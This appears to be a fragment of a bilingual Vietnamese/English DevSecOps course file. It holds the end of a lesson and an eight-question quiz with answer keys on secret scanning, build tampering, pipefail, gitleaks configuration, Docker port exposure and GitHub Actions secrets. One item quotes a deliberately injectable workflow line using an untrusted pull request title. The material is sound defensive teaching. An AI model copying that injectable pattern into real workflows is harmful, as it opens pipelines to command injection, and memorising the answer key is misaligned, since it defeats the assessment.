<tr><td>3–4</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">0.9 — Bắt đầu tại đây (2/2)</a></td></tr>
<tr><td>5–6</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">0.1 — Dựng lab</a></td></tr>
<tr><td>7–8</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-2-lab">0.2 — Lab 0 và Mốc dự án 0</a></td></tr>
</tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — đọc “không kêu gì” thành “an toàn”.</strong> Máy quét im lặng, job xanh, hay mối đe doạ ghi closed (đã đóng) chỉ nói rằng một phép kiểm cụ thể không thấy gì trong phần nó đã nhìn. Trước khi chọn đáp án, hãy hỏi: chính xác cái gì đã được kiểm, và còn đường nào chưa ai nhìn?</p></div>
<div class="note-ct"><p>Mang một câu hỏi về dự án của bạn. Với cuongthai.com (một VPS, ảnh build ở máy nhà, deploy bằng script chạy tay, bí mật trong <code>.env</code> trên máy chủ), mô tả hiện trạng chưa liệt kê bước quét bí mật nào. Đó là thứ nhỏ đáng thêm trước; bộ máy nặng hơn để tới khi có nhiều người đổi được thứ sẽ lên máy chủ.</p></div>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Bí mật, tiêm lệnh và ghim action: các quy tắc đứng sau câu 7 và 8.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Quét tệp khác quét lịch sử ra sao, và tệp cấu hình nối thêm vào bộ quy tắc mặc định thế nào.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "Your teammate committed a real API key, removed the line in the next commit and pushed. \"gitleaks dir\" prints \"no leaks found\"; \"gitleaks git\" prints \"leaks found: 1\". What do you do first?|||Bạn cùng nhóm commit một khoá API thật, xoá dòng đó ở commit sau rồi đẩy lên. \"gitleaks dir\" in \"no leaks found\", còn \"gitleaks git\" in \"leaks found: 1\". Việc làm TRƯỚC TIÊN là gì?",
            "options": [
              "Rewrite the history to drop that commit, force-push, then scan again until it is clean|||Viết lại lịch sử để bỏ commit đó, force-push (đẩy đè), rồi quét lại tới khi sạch",
              "Add the finding's fingerprint to .gitleaksignore so that the pipeline turns green again|||Thêm dấu vân tay của phát hiện vào .gitleaksignore để đường ống xanh trở lại",
              "Revoke the key at the provider and issue a new one, then tell the owner and check usage logs|||Thu hồi khoá ở nhà cung cấp và cấp khoá mới, rồi báo người phụ trách và xem log sử dụng",
              "Nothing urgent: the scan of the current files is clean, so the key is no longer exposed|||Chưa cần gấp: quét tệp hiện tại đã sạch nên khoá không còn bị lộ"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "The key is still in history, and copies may already exist, so it must stop working before anything else. Rewriting history is the most tempting answer, but clones, forks and caches may keep the old commit and the key would still work. Review lesson 0.8 and 0.9.|||Khoá vẫn nằm trong lịch sử và có thể đã bị chép, nên phải làm nó hết dùng được trước mọi việc khác. \"Viết lại lịch sử\" hấp dẫn nhất nhưng SAI thứ tự: bản clone, fork, cache có thể còn giữ commit cũ và khoá vẫn dùng được. Xem lại bài 0.8 và 0.9."
          },
          {
            "question": "A release has a valid vendor signature. An independent rebuild of the same, unchanged source gives a different hash, and the extra bytes turn out to be code nobody wrote in the repository. What is the right reading?|||Một bản phát hành có chữ ký hợp lệ của nhà sản xuất. Build lại độc lập từ đúng mã nguồn đó (không đổi) ra mã băm khác, và phần dư là đoạn mã không ai viết trong kho. Hiểu thế nào là đúng?",
            "options": [
              "The build step was likely tampered with before signing; a signature cannot show that|||Nhiều khả năng bước build đã bị can thiệp trước khi ký; chữ ký không cho thấy được điều đó",
              "The signature is valid, so the difference can only come from the person who rebuilt it|||Chữ ký hợp lệ nên bản phát hành đúng, khác biệt chỉ có thể do máy của người build lại",
              "The source repository must have been changed, because the artifact comes from the source|||Chắc chắn kho mã đã bị sửa lén, vì mọi byte của sản phẩm đều sinh ra từ mã nguồn",
              "The signing algorithm is too weak, so switching to a longer key would have blocked this|||Thuật toán ký quá yếu, chỉ cần đổi sang khoá dài hơn là đã chặn được đoạn mã lạ"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A signature proves the bytes did not change after signing, not that they were built honestly. \"Valid signature, so it is fine\" is the tempting trap: in the SolarWinds Orion case the build system was compromised. Rebuilds can also differ for harmless reasons such as timestamps, but unexplained code is not one of them. Review lesson 0.8.|||Chữ ký chứng minh các byte không đổi SAU khi ký, không chứng minh chúng được build đàng hoàng. Bẫy hấp dẫn là \"chữ ký hợp lệ thì ổn\": ở vụ SolarWinds Orion chính hệ thống build bị xâm nhập. Build lại cũng có thể lệch vì lý do vô hại (dấu thời gian), nhưng mã lạ thì không thuộc loại đó. Xem lại bài 0.8."
          },
          {
            "question": "A release script run by bash has three lines: \"set -e\", then \"node security/gate.mjs . | tee gate.log\", then \"echo releasing\". The gate finds a blocking issue and exits with code 1. What happens?|||Một script phát hành chạy bằng bash có ba dòng: \"set -e\", rồi \"node security/gate.mjs . | tee gate.log\", rồi \"echo releasing\". Cổng thấy lỗi chặn và thoát mã 1. Chuyện gì xảy ra?",
            "options": [
              "The script stops at the second line because set -e reacts to every failing command|||Script dừng ở dòng hai vì set -e phản ứng với mọi lệnh hỏng",
              "The script prints \"releasing\" but then ends with exit code 1, so CI still goes red|||Script vẫn in \"releasing\" nhưng kết thúc bằng mã thoát 1 nên CI vẫn đỏ",
              "The script stops because tee refuses to write the output of a program that failed|||Script dừng vì tee không chịu ghi output của chương trình đã hỏng",
              "The script prints \"releasing\" and ends with exit code 0, as if the gate had passed|||Script in \"releasing\" và kết thúc bằng mã thoát 0, như thể cổng đã cho qua"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Without pipefail, the status of a pipeline is the status of its last command, here tee, which succeeds. \"set -e stops it\" is the most tempting answer and it is wrong for exactly this reason. Use \"set -eo pipefail\", or drop the pipe and test the gate with \"if\". Review lesson 0.9.|||Không có pipefail thì mã thoát của cả ống là của lệnh CUỐI, ở đây là tee, và tee thành công. \"set -e sẽ dừng\" hấp dẫn nhất nhưng sai đúng vì lý do đó. Dùng \"set -eo pipefail\", hoặc bỏ pipe và kiểm cổng bằng \"if\". Xem lại bài 0.9."
          },
          {
            "question": "The gate was green yesterday. Today, with no code change, it prints \"BLOCK sca:high DEMO-2026-0001 demo-upload@1.2.0 (exception expired 2026-12-31)\". Version 1.3.0 fixes it. A release is due. What is the best move?|||Hôm qua cổng còn xanh. Hôm nay, không sửa dòng mã nào, nó in \"BLOCK sca:high DEMO-2026-0001 demo-upload@1.2.0 (exception expired 2026-12-31)\". Bản 1.3.0 đã vá. Sắp tới giờ phát hành. Nên làm gì?",
            "options": [
              "Change \"expires\" to a date far in the future so that this finding never blocks again|||Đổi \"expires\" sang một ngày thật xa, để phát hiện này không chặn nữa",
              "Upgrade to 1.3.0, run the tests and the gate; if that fails, ask an approver for a dated exception|||Nâng lên 1.3.0, chạy test và cổng; nếu không được thì xin người có quyền cấp ngoại lệ có hạn",
              "Remove \"sca:high\" from the blocking list for now and put it back after the release|||Tạm bỏ \"sca:high\" khỏi danh sách chặn, phát hành xong thì thêm lại",
              "Re-run the job a few times, since nothing in the code changed since it was green|||Chạy lại job vài lần, vì mã không đổi gì từ lúc nó còn xanh"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "The expiry did its job: a temporary permission ended. Fix first; if the fix cannot ship, someone other than you with authority grants a new exception with a reason and a date. Removing \"sca:high\" is tempting under time pressure, but it opens the door for every other high finding too. Review lesson 0.9.|||Ngày hết hạn đã làm đúng việc: giấy phép tạm đã hết. Sửa trước; chưa sửa kịp thì người có thẩm quyền (không phải chính bạn) cấp ngoại lệ mới có lý do và ngày hết. Bỏ \"sca:high\" nghe hấp dẫn khi gấp, nhưng nó mở cửa cho mọi lỗi mức cao khác. Xem lại bài 0.9."
          },
          {
            "question": "A project contains one planted fake token. After you add a .gitleaks.toml holding only your own rule for \"LABFLOW_\" followed by 8 digits, the scan exits 0 with 0 findings. Before, it reported 1. Why?|||Một dự án có đúng một token giả cài làm mồi. Sau khi bạn thêm .gitleaks.toml chỉ chứa quy tắc riêng cho \"LABFLOW_\" kèm 8 chữ số, lượt quét thoát mã 0, 0 phát hiện. Trước đó nó báo 1. Vì sao?",
            "options": [
              "gitleaks crashed while reading the file, and a crash is reported as a clean scan|||gitleaks chết khi đọc tệp cấu hình, mà chết thì được báo thành quét sạch",
              "Your rule matched the token first and marked it as an allowed value of the project|||Quy tắc của bạn khớp token trước và đánh dấu nó là giá trị được phép",
              "gitleaks remembers findings it has already shown and does not report them twice|||gitleaks nhớ các phát hiện đã hiện một lần nên không báo lại",
              "The file replaced the built-in rules; it needs [extend] with useDefault = true|||Tệp này thay mất bộ quy tắc có sẵn; cần thêm [extend] với useDefault = true"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "A custom config without \"[extend] useDefault = true\" replaces the default rules, so nothing looks for the token any more. The crash explanation is tempting but backwards: in lesson 0.1 a broken config gave exit code 1 and no report. Keep a canary so that you notice such silence. Review lesson 0.1.|||Cấu hình riêng thiếu \"[extend] useDefault = true\" sẽ THAY THẾ bộ quy tắc mặc định, nên không còn gì đi tìm token đó. Giả thuyết \"công cụ chết\" hấp dẫn nhưng ngược: ở bài 0.1, tệp cấu hình hỏng cho mã thoát 1 và không có báo cáo. Hãy giữ một canary để phát hiện kiểu im lặng này. Xem lại bài 0.1."
          },
          {
            "question": "In a coffee shop you start OWASP Juice Shop (a deliberately vulnerable app) with Docker Compose and the line ports: \"3000:3000\". It opens fine at http://127.0.0.1:3000. What is true?|||Ngồi quán cà phê, bạn bật OWASP Juice Shop (ứng dụng cố ý có lỗ hổng) bằng Docker Compose với dòng ports: \"3000:3000\". Mở http://127.0.0.1:3000 chạy tốt. Điều nào đúng?",
            "options": [
              "It is private, because you only ever open it through the address 127.0.0.1|||Nó riêng tư, vì bạn chỉ mở nó qua 127.0.0.1 và không đưa địa chỉ máy mình cho ai cả",
              "It is published on all interfaces; write \"127.0.0.1:3000:3000\" to keep it local|||Nó được công bố trên mọi card mạng; viết \"127.0.0.1:3000:3000\" để chỉ máy bạn vào được",
              "It is private, because a container has its own network that the Wi-Fi cannot reach|||Nó riêng tư, vì container có mạng riêng của Docker nên thiết bị trong Wi-Fi không chạm tới được",
              "It is exposed only if you also add a firewall rule that opens port 3000 to others|||Nó chỉ bị lộ nếu bạn còn tự thêm luật tường lửa mở cổng 3000 cho người khác"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "Without a host address, Docker publishes the port on every network interface, so others on the same network may reach it. \"I only use 127.0.0.1\" is the tempting mistake: how you visit it does not limit who else can. Stop the target when you finish. Review lesson 0.1.|||Không ghi địa chỉ phía trước thì Docker công bố cổng trên mọi card mạng, người cùng mạng có thể vào được. Lỗi hấp dẫn là \"tôi chỉ dùng 127.0.0.1\": cách BẠN truy cập không giới hạn người khác. Học xong nhớ tắt bia tập. Xem lại bài 0.1."
          },
          {
            "question": "A workflow step contains this line: run: echo \"Building PR ${{ github.event.pull_request.title }}\". actionlint warns that the value is untrusted. Which change really stops a pull request title from running as a command?|||Một bước trong workflow có dòng này: run: echo \"Building PR ${{ github.event.pull_request.title }}\". actionlint cảnh báo giá trị này không tin được. Sửa kiểu nào thì tiêu đề pull request mới THẬT SỰ không chạy thành lệnh được?",
            "options": [
              "Set env: PR_TITLE to that expression, and write \"$PR_TITLE\" inside the script|||Gán biểu thức đó cho env: PR_TITLE, rồi trong script viết \"$PR_TITLE\"",
              "Set env: PR_TITLE to that expression, and write \"${{ env.PR_TITLE }}\" inside the script|||Gán biểu thức đó cho env: PR_TITLE, rồi trong script viết \"${{ env.PR_TITLE }}\"",
              "Keep the expression where it is, but wrap it in single quotes instead of double quotes|||Giữ nguyên biểu thức ở đó, chỉ bọc bằng nháy đơn thay cho nháy kép",
              "Keep the script as it is, and add permissions: contents: read at the top of the file|||Giữ nguyên script, thêm permissions: contents: read ở đầu tệp"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "With \"$PR_TITLE\" the shell receives the title as data. The \"env\" expression form is the most tempting wrong answer: it is still pasted into the script text before the shell reads it, and in our test actionlint 1.7.12 stayed silent on it. A title can close single quotes too; read-only permissions limit damage but the command still runs. Review lessons 0.8 and 0.2.|||Với \"$PR_TITLE\", shell nhận tiêu đề như DỮ LIỆU. Đáp án sai hấp dẫn nhất là viết lại bằng biểu thức env: nó vẫn bị DÁN vào chữ của script trước khi shell đọc, và trong lần thử của bài, actionlint 1.7.12 không kêu. Tiêu đề cũng đóng được nháy đơn; quyền chỉ đọc giảm thiệt hại nhưng lệnh vẫn chạy. Xem lại bài 0.8 và 0.2."
          },
          {
            "question": "In your hardened workflow, DEPLOY_KEY is a repository secret passed to a single step of the deploy job, which runs only on pushes to main. A teammate has write access. Is the key now out of their reach?|||Trong workflow đã siết, DEPLOY_KEY là secret cấp kho (repository secret), chỉ truyền cho đúng một bước của job deploy, và job đó chỉ chạy khi push lên main. Một bạn trong nhóm có quyền ghi. Khoá đã ngoài tầm tay của bạn ấy chưa?",
            "options": [
              "Yes: only the one step that declares it in env can ever read the value of the key|||Rồi: chỉ đúng bước khai nó trong env mới đọc được khoá, người trong nhóm không có đường nào khác",
              "Yes, as long as main requires a reviewed pull request before anything is merged|||Rồi, miễn là nhánh main bắt buộc mọi thay đổi đi qua pull request có người duyệt trước khi merge",
              "No: they can edit a workflow on a branch; use an environment secret limited to a protected main|||Chưa: bạn ấy sửa được workflow trên nhánh khác; dùng secret của environment chỉ cho main đã được bảo vệ",
              "No: but pinning every action to a full commit SHA closes this remaining path|||Chưa: nhưng ghim mọi action theo SHA đầy đủ của commit là bịt được đường này"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "A workflow is a file in the repository: with write access one can push a branch whose workflow reads a repository secret. Move the key into an environment restricted to main, delete the repository-level copy, and also protect main. Protecting main alone is tempting but does not cover other branches. Plan limits apply (on GitHub Free, environment secrets are for public repositories). Review lesson 0.2.|||Workflow là một tệp trong kho: có quyền ghi thì đẩy được một nhánh có workflow đọc secret cấp kho. Hãy chuyển khoá vào environment chỉ cho main, xoá bản cấp kho, và bảo vệ cả main. \"Bảo vệ main là đủ\" hấp dẫn nhưng không phủ các nhánh khác. Có giới hạn theo gói (GitHub Free: secret của environment chỉ cho kho công khai). Xem lại bài 0.2."
          }
        ]
      },
    },
  ],
};
